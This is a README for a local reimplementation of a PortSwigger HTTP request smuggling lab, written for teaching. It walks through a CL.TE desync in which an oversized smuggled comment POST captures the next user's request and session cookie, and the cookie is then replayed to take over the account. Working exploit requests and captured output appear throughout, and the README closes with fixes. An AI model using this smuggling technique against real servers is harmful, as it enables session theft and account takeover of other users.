# Lab: Exploiting HTTP request smuggling to capture other users' requests

> **PortSwigger Web Security Academy — PRACTITIONER** · white-box reimplementation (Python + Docker, custom CL.TE front-end/back-end)
>
> **Original lab ID format:** `https://YOUR-LAB-ID.web-security-academy.net/`
> **Objective:** smuggle a request to the back-end so the **next user's request is stored** in the application, then retrieve it and use the victim's cookie to access their account.
> **Prerequisite:** understand [HTTP request smuggling](https://portswigger.net/web-security/request-smuggling).

A hands-on, white-box recreation: you read the exact framing logic of two servers, drive a CL.TE desync so a comment form swallows the beginning of the victim's next request (including its `Cookie` header), and then replay that cookie to log in as the victim.

---

## 1. TL;DR — run it

```bash
docker compose up --build
```

| Service | URL | What it runs |
|---|---|---|
| `frontend` | http://academy.lvh.me:3400 | **CL-only proxy + URL-keyed cache** — the attack entry |
| `backend` | internal (`backend:3001`) | **TE(chunked)-aware origin** with the comment capture sink |

No Docker? `pip install -r requirements.txt`, then `python backend.py` + `python frontend.py` (Python ≥ 3.11, point `BACKEND_URL` at the backend).

```bash
# Rebuild / restart cleanly (the back-end connection desyncs after each attack)
docker compose up --build -d
DOCKER_COMPOSE: docker compose restart backend
# Flush state before replaying
curl -s 'http://127.0.0.1:3400/reset' -H 'Host: academy.lvh.me:3400' >/dev/null
# Watch the desync live
docker compose logs -f backend
```

Accounts: `wiener:peter` (attacker) · the **victim** is `carlos`, whose session
cookie the backend pre-seeds as `session=capture-victim` (see §9 for why).

---

## 2. The challenge

Same front-end/back-end split as the sibling cache-poisoning lab:

```
browser ──► frontend (:3400)  ──►  backend (:3001)
            • frames bodies by Content-Length ONLY
            • ONE persistent keep-alive connection to the backend
                                        • honours Transfer-Encoding: chunked
                                        • keep-alive + buffered reads
```

The **CL.TE desync** gives the attacker a way to make the back-end execute a
**second, attacker-crafted request** that the front-end never saw. That
smuggled request goes to the blog's **comment form** — and comment bodies are
stored verbatim and rendered back on the blog post.

The trick: declare the smuggled comment's `Content-Length` **larger than its
real body**. The back-end keeps reading the missing bytes from the connection
buffer — and those bytes are the **beginning of the NEXT request** served on
the same connection, i.e. the **victim's request**, including its `Cookie`
header. The whole captured prefix is stored as the comment.

| Server | Frames the body by | This request is "over" |
|---|---|---|
| front-end | `Content-Length` | the entire smuggling body |
| back-end | `Transfer-Encoding` (chunked) | right after the `0` chunk |

What the back-end reads as "the rest of the comment body" is what the victim
sends next. Store → view → copy the cookie → log in as the victim.

Start here:

```
http://academy.lvh.me:3400/            →  open a post → "Next post" → Comment
http://academy.lvh.me:3400/login       →  wiener : peter
```

---

## 3. Step-by-step solution (mirrors the official one, on local hosts)

### Step 1 — log in and grab a CSRF token

Log in as `wiener:peter`, open a blog post, note the hidden `csrf` input in the
comment form. The main `/login` is CSRF-protected; the **comment form** also
carries a token, so the smuggled request must include a valid one.

### Step 2 — confirm a normal comment POST, with `comment` LAST

Submit a normal comment. Confirmed working:

```
POST /post/comment HTTP/1.1
Cookie: session=<wiener-sid>
Content-Type: application/x-www-form-urlencoded
Content-Length: …

csrf=…&postId=2&name=Normal+User&email=n%40n.net&website=&comment=baseline
```

> **Why `comment` must be last** (official solution): the captured victim
> bytes are appended right after the body we send. Every captured byte ends up
> inside the *last* form field — the comment text — so nothing breaks parsing
> and everything appears in the stored comment.

### Step 3 — smuggle an oversized comment POST

Send the CL.TE smuggling request. The back-end dechunks at `0`, leaving our
inner `POST /post/comment` buffered with a `Content-Length` that is
**200 bytes larger** than its real body:

```
POST / HTTP/1.1
Host: academy.lvh.me:3400
Content-Type: application/x-www-form-urlencoded
Content-Length: 284                 ← front-end frames by CL
Transfer-Encoding: chunked          ← back-end frames by TE

0

POST /post/comment HTTP/1.1
Host: academy.lvh.me:3400
Content-Type: application/x-www-form-urlencoded
Cookie: session=<wiener-sid>
Content-Length: 379                 ← real body + 200 captured bytes

csrf=…&postId=5&name=Carlos+Montoya&email=carlos%40normal-user.net&website=&comment=test
```

The back-end now blocks waiting for 200 more "body" bytes.

### Step 4 — the victim visits

Our simulated victim (their own browser connection, like the lab's victim bot)
posts a comment too. Because the front-end routes **every** request over the
same shared back-end connection, the back-end consumes the first ~200 bytes of
the victim's request — **its request line, headers and `Cookie`** — as the
missing comment body, stores the comment, and only then parses the remainder.

### Step 5 — view the post, find the captured request

```
GET /post?postId=5
```

![Step 1 - blog post with the comment form](evidence/step-1-blog.png)

The stored comment contains the captured victim request:

```text
testPOST /post/comment HTTP/1.1
Host: academy.lvh.me:3400
Content-Type: application/x-www-form-urlencoded
Cookie: session=capture-victim
X-Forwarded-For: 10.0.0.7
Content-Length: 163

csrf=victim-c…
```

> ⚠ Like the official lab, the victim only browses **intermittently** and the
> back-end connection desyncs after the attack — you may need to repeat the
> attack (restart the back-end between attempts) a few times before a capture
> lands.

Raw transcript ([evidence/raw-capture-transcript.txt](evidence/raw-capture-transcript.txt)).

### Step 6 — use the victim's cookie

With the captured `session=capture-victim`, access the victim's account:

```
GET /my-account
Cookie: session=capture-victim

→ 200 OK   Your username is: carlos   (Congratulations, you solved the lab!)
```

![Step 2 - login page](evidence/step-2-login.png) ![Step 3 - comment form with CSRF token](evidence/step-3-comment-form.png)

---

## 4. White-box: what the vulnerable code actually looks like

Everything is in [`frontend.py`](frontend.py) and [`backend.py`](backend.py)
plus the shared [`http_io.py`](http_io.py) — study the comments in place.

**Front-end framing: Content-Length ONLY** (`frontend.py` → `read_client_request`):

```python
if "content-length" in headers:
    body = conn.read_exact(int(headers["content-length"]))
return head + b"\r\n\r\n" + body   # TE header forwarded, never used for framing
```

**Back-end framing: TE wins** (`http_io.py` → `read_body`):

```python
if "chunked" in te.lower():
    return conn.read_chunked()     # stops at the 0-chunk; the REST stays buffered
```

**The capture sink** (`backend.py` → `POST /post/comment`):

```python
data = parse_qs(body.decode("latin-1", "replace"))
...
comment = (data.get("comment") or [""])[0]
COMMENTS.append({"post_id": pid, "name": name, "comment": comment})
```

The body is read with `Content-Length`, so an oversized smuggled
`Content-Length` makes `read_exact` consume the start of the next request on
the same connection — and since `comment` is the last field, the captured
bytes land inside `comment` and get stored + rendered.

**Data flow of the attack:**

```
attacker                          back-end (TE-aware, keep-alive+buffer)
   │  smuggled POST /post/comment
   │    Content-Length: real + 200
   ▼
route() reads 200 "missing" body bytes
   │
   ▼  victim's next request arrives on the SAME connection
   │  POST /post/comment HTTP/1.1
   │  Cookie: session=capture-victim    ← first 200 bytes consumed as body
   │
   ▼
comment body = attacker-body + (victim request start, incl. Cookie)
   │
   ▼
stored + rendered on /post?postId=5
   │
   ▼
attacker reads comment → copies Cookie → /my-account → solved
```

The exploit requires three conditions:

```text
CL.TE desync (front-end CL, back-end TE, shared keep-alive connection)
        +
A sink that stores request BODY content verbatim (the comment form)
        +
The comment parameter LAST and an oversized Content-Length on the smuggled request
        =
The victim's request start (incl. Cookie) ends up stored in the app
```

---

## 5. Why "capture other users' requests"?

Unlike reflected XSS or CSRF — where an attacker needs the victim to perform a
specific *action* — this primitive captures whatever the victim sends **next**
on the shared back-end connection, whether they were posting a comment,
viewing a page, or submitting a form. The captured blob is raw HTTP: request
line, headers, body. That is why it can exfiltrate **session cookies** that the
attacker never had access to, and escalate straight to **account takeover**
(`/my-account`).

The reimplementation mirrors the lab's pedagogy exactly:

1. The comment form is the **user-content store** (its body is echoed back —
   the "stored request" channel).
2. The oversized `Content-Length` is the **capture size** knob: too small and
   you miss the cookie, too large and you swallow the whole request (the
   official hint says to *slowly increase it* until the whole cookie is
   captured).
3. The victim is a **separate browser** — captured via the shared back-end
   connection, exactly like the lab's simulated victim bot.

---

## 6. Verification without a browser

```bash
# Full end-to-end chain (login → smuggle → victim → retrieve → solve):
python tests/verify_capture.py
```

Manual notes:

- After each successful attack the shared back-end connection is desynced —
  restart the back-end before re-running: `docker compose restart backend`.
- The official hint "increase the Content-Length until the whole cookie is
  captured" maps to `extra` in `tests/verify_capture.py` (default 200).
- `GET /reset` (frontend) clears the comment store.

---

## 7. The fixes

| Layer | Vulnerable behaviour | Fix |
|---|---|---|
| Front-end framing | CL only; forwards `Transfer-Encoding` verbatim | reject requests carrying both CL and TE (RFC 7230 §3.3.3) |
| Front-end connection | one persistent keep-alive connection to the origin | match each response to its request explicitly; drop the connection on ambiguity |
| Comment sink | accepts oversized Content-Length and stores bodies verbatim | cap body size; re-validate form fields; never store raw request bytes |
| Comment rendering | renders stored text (escaped, but still reflects attacker-controlled content) | treat comments as data and strip control chars/headers |

Production-grade defence in depth:

- Normalise framing at the edge (HTTP/2 end-to-end, strict CL/TE rejection).
- Do not share one origin connection across clients without explicit
  request/response correlation.
- Store user content in a database, never paste raw request bytes into it.
- Limit `Content-Length` and cap stored field sizes.

---

## 8. Learning checklist

- [ ] Explain why the front-end's CL framing and the back-end's TE framing enable PRISM-style capture.
- [ ] Explain why the comment parameter must be last in the smuggled body.
- [ ] Explain how oversized `Content-Length` makes the back-end consume the next request's bytes.
- [ ] Explain why the captured bytes include the victim's `Cookie` header.
- [ ] Reproduce the chain locally and recover `capture-victim` from a comment.
- [ ] Access `/my-account` with the captured cookie (solved).
- [ ] Explain the fix (never trust framing from clients; never store raw request bytes).

---

## 9. Honesty notes

- **The victim is simulated locally.** The official lab runs a real victim bot
  that posts comments to the blog every few requests. A single local browser
  can't run a second actor, so this lab pre-seeds the victim's session cookie
  (`session=capture-victim`, user `carlos`) and the tests deliver a realistic
  victim comment-POST over a separate connection. The *mechanism being
  learned* — the victim's request head being swallowed and stored — is fully
  preserved and verified.
- **`/simulate-victim`** on the backend plants the victim cookie in *your*
  browser (helper for trying the final step by hand).
- **Restart between attempts** — the back-end deranges after each attack; this
  is not a bug but the same desync the lab teaches you to control.

---

*White-box reimplementation for the [PortSwigger Labs write-ups collection](../../README.md). Source: PortSwigger Web Security Academy — [Exploiting HTTP request smuggling to capture other users' requests](https://portswigger.net/web-security/request-smuggling/exploiting/lab-capture-other-users-requests).*